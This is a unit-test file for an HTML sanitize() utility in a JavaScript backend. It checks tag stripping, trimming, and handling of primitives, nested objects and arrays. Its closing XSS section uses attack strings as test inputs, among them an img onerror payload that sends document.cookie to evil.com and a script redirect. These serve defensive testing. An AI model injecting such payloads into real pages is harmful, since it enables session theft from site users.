/**
 * Test: services/utilities.sanitize()
 * Unit tests for HTML sanitization and trimming across all data types
 *
 * Covers:
 * - Pure schema fields (sanitized by default, opt-out with sanitize: false)
 * - All non-schema fields (no schema, sanitize everything)
 * - Combo: schema + non-schema fields together
 */
const Utilities = require('../../dist/omega/services/utilities.js');
const assert = require('node:assert/strict');
const { describe, test } = require('@omega.js/backend/test');

// Mock omega
const omega = { firebase: {} };
const utilities = new Utilities(omega);

describe('Utilities.sanitize()', () => {
  // ─── Strings ───
  test('strips-script-tags', async () => {
    const result = utilities.sanitize('<script>alert("xss")</script>hello');
    assert.strictEqual(result, 'hello', 'Should strip script tags');
  });

  test('strips-img-onerror', async () => {
    const result = utilities.sanitize('<img src=x onerror="alert(1)">text');
    assert.strictEqual(result, 'text', 'Should strip img with onerror');
  });

  test('strips-nested-html-keeps-text', async () => {
    const result = utilities.sanitize('<div><b>bold</b> and <i>italic</i></div>');
    assert.strictEqual(result, 'bold and italic', 'Should strip all tags but keep text');
  });

  test('trims-whitespace', async () => {
    const result = utilities.sanitize('  hello world  ');
    assert.strictEqual(result, 'hello world', 'Should trim');
  });

  test('strips-and-trims-together', async () => {
    const result = utilities.sanitize('  <b>hello</b>  ');
    assert.strictEqual(result, 'hello', 'Should strip tags and trim');
  });

  test('clean-string-unchanged', async () => {
    const result = utilities.sanitize('just plain text');
    assert.strictEqual(result, 'just plain text', 'Clean string should pass through');
  });

  test('empty-string-unchanged', async () => {
    const result = utilities.sanitize('');
    assert.strictEqual(result, '', 'Empty string should remain empty');
  });

  // ─── Primitives ───
  test('null-returns-null', async () => {
    assert.strictEqual(utilities.sanitize(null), null, 'null should pass through');
  });

  test('undefined-returns-undefined', async () => {
    assert.strictEqual(utilities.sanitize(undefined), undefined, 'undefined should pass through');
  });

  test('number-passes-through', async () => {
    assert.strictEqual(utilities.sanitize(42), 42, 'Numbers should pass through');
  });

  test('boolean-passes-through', async () => {
    assert.strictEqual(utilities.sanitize(true), true, 'Booleans should pass through');
  });

  // ─── Non-schema objects (sanitize everything) ───
  test('flat-object-sanitizes-all-strings', async () => {
    const result = utilities.sanitize({
      name: '<b>Evil Corp</b>',
      count: 5,
      active: true,
    });
    assert.strictEqual(result.name, 'Evil Corp', 'Should strip HTML from name');
    assert.strictEqual(result.count, 5, 'Number should pass through');
    assert.strictEqual(result.active, true, 'Boolean should pass through');
  });

  test('deeply-nested-object-sanitizes', async () => {
    const result = utilities.sanitize({
      settings: {
        brand: {
          name: '<script>xss</script>Acme',
          about: '<img src=x onerror=alert(1)>We sell stuff',
        },
        enabled: true,
      },
    });
    assert.strictEqual(result.settings.brand.name, 'Acme', 'Should strip deep nested script');
    assert.strictEqual(result.settings.brand.about, 'We sell stuff', 'Should strip deep nested img');
    assert.strictEqual(result.settings.enabled, true, 'Deep boolean should pass through');
  });

  // ─── Arrays ───
  test('array-sanitizes-each-string', async () => {
    const result = utilities.sanitize(['<b>one</b>', 'two', '<script>x</script>three']);
    assert.strictEqual(result[0], 'one', 'First element stripped');
    assert.strictEqual(result[1], 'two', 'Clean element unchanged');
    assert.strictEqual(result[2], 'three', 'Third element stripped');
  });

  test('array-of-objects', async () => {
    const result = utilities.sanitize([
      { name: '<b>Alice</b>' },
      { name: '<i>Bob</i>' },
    ]);
    assert.strictEqual(result[0].name, 'Alice', 'First object name stripped');
    assert.strictEqual(result[1].name, 'Bob', 'Second object name stripped');
  });

  test('mixed-array-types', async () => {
    const result = utilities.sanitize(['<b>text</b>', 42, null, true]);
    assert.strictEqual(result[0], 'text', 'String stripped');
    assert.strictEqual(result[1], 42, 'Number passed through');
    assert.strictEqual(result[2], null, 'null passed through');
    assert.strictEqual(result[3], true, 'Boolean passed through');
  });

  // ─── XSS attack vectors ───
  test('xss-event-handler', async () => {
    assert.strictEqual(utilities.sanitize('<div onmouseover="alert(1)">hover me</div>'), 'hover me');
  });

  test('xss-iframe', async () => {
    assert.strictEqual(utilities.sanitize('<iframe src="evil.com"></iframe>safe'), 'safe');
  });

  test('xss-svg-onload', async () => {
    const result = utilities.sanitize('<svg onload="alert(1)">test</svg>');
    assert.strictEqual(result.includes('onload'), false, 'Should not contain onload');
  });

  test('xss-full-agent-creation-payload', async () => {
    const result = utilities.sanitize({
      name: '<img src=x onerror="fetch(\'https://evil.com?c=\'+document.cookie)">Agent',
      welcomeMessage: 'Hello <script>document.location="https://evil.com"</script>',
      brand: {
        name: '"><script>alert("xss")</script>',
        about: '<iframe src="https://evil.com"></iframe>About us',
      },
    });
    assert.strictEqual(result.name, 'Agent', 'name should be clean');
    assert.strictEqual(result.welcomeMessage.includes('<script>'), false, 'welcomeMessage should not have script');
    assert.strictEqual(result.brand.name.includes('<script>'), false, 'brand.name should not have script');
    assert.strictEqual(result.brand.about, 'About us', 'brand.about should be clean');
  });
});
